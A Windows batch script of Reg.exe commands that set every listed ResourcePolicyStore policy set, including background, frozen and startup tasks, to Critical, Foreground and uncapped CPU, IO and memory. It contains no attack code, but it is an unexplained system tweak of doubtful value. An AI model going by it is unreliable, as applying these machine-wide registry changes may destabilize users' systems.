Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransfer" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransfer" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransfer" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransfer" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransfer" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransfer" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransferNetworkState" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransferNetworkState" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransferNetworkState" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransferNetworkState" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransferNetworkState" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\BackgroundTransferNetworkState" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Balloon" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Balloon" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Balloon" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Balloon" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Balloon" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Balloon" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CalendarProviderAsChild" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CalendarProviderAsChild" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CalendarProviderAsChild" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CalendarProviderAsChild" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CalendarProviderAsChild" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CalendarProviderAsChild" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEvent" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEvent" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEvent" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEvent" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEvent" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEvent" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEventHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEventHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEventHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEventHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEventHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CallingEventHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ChatMessageNotification" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ChatMessageNotification" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ChatMessageNotification" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ChatMessageNotification" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ChatMessageNotification" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ChatMessageNotification" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ComponentTarget" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ComponentTarget" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ComponentTarget" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ComponentTarget" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ComponentTarget" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ComponentTarget" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ContinuousBackgroundExecution" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ContinuousBackgroundExecution" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ContinuousBackgroundExecution" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ContinuousBackgroundExecution" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ContinuousBackgroundExecution" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ContinuousBackgroundExecution" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CortanaSpeechBackground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CortanaSpeechBackground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CortanaSpeechBackground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CortanaSpeechBackground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CortanaSpeechBackground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CortanaSpeechBackground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CreateProcess" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CreateProcess" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CreateProcess" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CreateProcess" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CreateProcess" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\CreateProcess" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultModernBackgroundTask" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultModernBackgroundTask" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultModernBackgroundTask" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultModernBackgroundTask" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultModernBackgroundTask" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultModernBackgroundTask" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE2" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE2" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE2" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE2" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE2" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\DefaultPPLE2" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcess" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcess" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcess" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcess" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcess" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcess" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcessNormalPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcessNormalPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcessNormalPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcessNormalPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcessNormalPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmCreateProcessNormalPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHost" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHost" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHost" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHost" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHost" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHost" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostPPLE" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostPPLE" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostPPLE" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostPPLE" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostPPLE" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\EmptyHostPPLE" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\FileProviderTarget" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\FileProviderTarget" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\FileProviderTarget" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\FileProviderTarget" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\FileProviderTarget" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\FileProviderTarget" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundAgent" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundAgent" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundAgent" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundAgent" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundAgent" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundAgent" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundCachedFileUpdater" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundCachedFileUpdater" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundCachedFileUpdater" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundCachedFileUpdater" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundCachedFileUpdater" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundCachedFileUpdater" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ForegroundTaskCompletion" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Frozen" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Frozen" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Frozen" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Frozen" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Frozen" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Frozen" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GenericExtendedExecution" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GenericExtendedExecution" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GenericExtendedExecution" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GenericExtendedExecution" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GenericExtendedExecution" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GenericExtendedExecution" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GeofenceTask" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GeofenceTask" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GeofenceTask" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GeofenceTask" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GeofenceTask" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\GeofenceTask" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundAgent" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundAgent" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundAgent" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundAgent" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundAgent" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundAgent" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundDemoted" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundDemoted" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundDemoted" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundDemoted" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundDemoted" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundDemoted" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundTransfer" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundTransfer" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundTransfer" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundTransfer" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundTransfer" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\HighPriorityBackgroundTransfer" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\IoTStartupTask" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\IoTStartupTask" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\IoTStartupTask" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\IoTStartupTask" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\IoTStartupTask" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\IoTStartupTask" /v "Memory" /t REG_SZ /d "NoCap" /f
